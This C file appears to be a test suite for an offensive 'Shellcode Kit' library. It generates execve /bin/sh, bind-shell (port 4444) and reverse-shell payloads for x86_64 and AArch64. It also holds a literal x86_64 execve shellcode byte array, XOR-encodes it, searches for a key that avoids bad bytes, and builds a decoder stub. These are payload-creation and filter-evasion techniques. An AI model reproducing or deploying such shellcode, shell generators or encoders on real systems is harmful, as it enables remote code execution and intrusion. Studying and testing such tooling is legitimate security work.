#include <aio/aio.h>
#include <aio/shellcode.h>
#include <stdio.h>
#include <assert.h>
#include <string.h>

int main(void) {
    printf("Testing Shellcode Kit...\n");

    uint8_t buf[256];
    size_t len = 0;

    aio_sc_template_config_t cfg = {
        .arch = AIO_ARCH_X86_64,
        .type = AIO_SC_TEMPLATE_EXECVE,
        .cmd = "/bin/sh"
    };

    aio_error_t err = aio_sc_template_generate(&cfg, NULL, &len);
    assert(err == AIO_OK && len > 0 && len <= sizeof(buf));

    err = aio_sc_template_generate(&cfg, buf, &len);
    assert(err == AIO_OK);
    printf("[OK] x86_64 execve shellcode generated (%zu bytes)\n", len);

    cfg.arch = AIO_ARCH_AARCH64;
    err = aio_sc_template_generate(&cfg, NULL, &len);
    assert(err == AIO_OK);

    err = aio_sc_template_generate(&cfg, buf, &len);
    assert(err == AIO_OK);
    printf("[OK] AArch64 execve shellcode generated (%zu bytes)\n", len);

    cfg.type = AIO_SC_TEMPLATE_BIND;
    cfg.port = 4444;
    cfg.arch = AIO_ARCH_X86_64;
    err = aio_sc_template_generate(&cfg, buf, &len);
    assert(err == AIO_OK);
    printf("[OK] x86_64 bind shell generated (%zu bytes)\n", len);

    cfg.type = AIO_SC_TEMPLATE_REVERSE;
    cfg.ip = "127.0.0.1";
    err = aio_sc_template_generate(&cfg, buf, &len);
    assert(err == AIO_OK);
    printf("[OK] x86_64 reverse shell generated (%zu bytes)\n", len);

    uint8_t test_data[] = {0x48, 0x31, 0xff, 0x57, 0x57, 0x5e, 0x5a, 0x48, 0xbf, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00, 0x57, 0x54, 0x5f, 0x6a, 0x3b, 0x58, 0x0f, 0x05};
    size_t test_len = sizeof(test_data);
    uint8_t enc_data[64];
    memcpy(enc_data, test_data, test_len);

    aio_sc_encoder_ctx_t enc_ctx = {
        .data = enc_data,
        .len = test_len,
        .key = 0x42,
        .type = AIO_SC_ENC_XOR
    };
    err = aio_sc_encode(&enc_ctx);
    assert(err == AIO_OK);
    printf("[OK] XOR encode/decode works\n");

    aio_sc_encoder_ctx_t dec_ctx = {
        .data = enc_data,
        .len = test_len,
        .key = 0x42,
        .type = AIO_SC_ENC_XOR
    };
    err = aio_sc_decode(&dec_ctx);
    assert(err == AIO_OK);
    assert(memcmp(enc_data, test_data, test_len) == 0);
    printf("[OK] Decode restores original\n");

    uint8_t bad_bytes[] = {0x00, 0x0a, 0x0d};
    uint8_t key = 0;
    err = aio_sc_find_key(test_data, test_len, AIO_SC_ENC_XOR, bad_bytes, 3, &key);
    assert(err == AIO_OK);
    printf("[OK] Key finder works (found 0x%02x)\n", key);

    uint8_t decoder[128];
    size_t dec_len = 0;
    err = aio_sc_decoder_stub(AIO_ARCH_X86_64, AIO_SC_ENC_XOR, 0x42, NULL, &dec_len);
    assert(err == AIO_OK && dec_len > 0);
    err = aio_sc_decoder_stub(AIO_ARCH_X86_64, AIO_SC_ENC_XOR, 0x42, decoder, &dec_len);
    assert(err == AIO_OK);
    printf("[OK] Decoder stub generated (%zu bytes)\n", dec_len);

    printf("All shellcode tests passed!\n");
    return 0;
}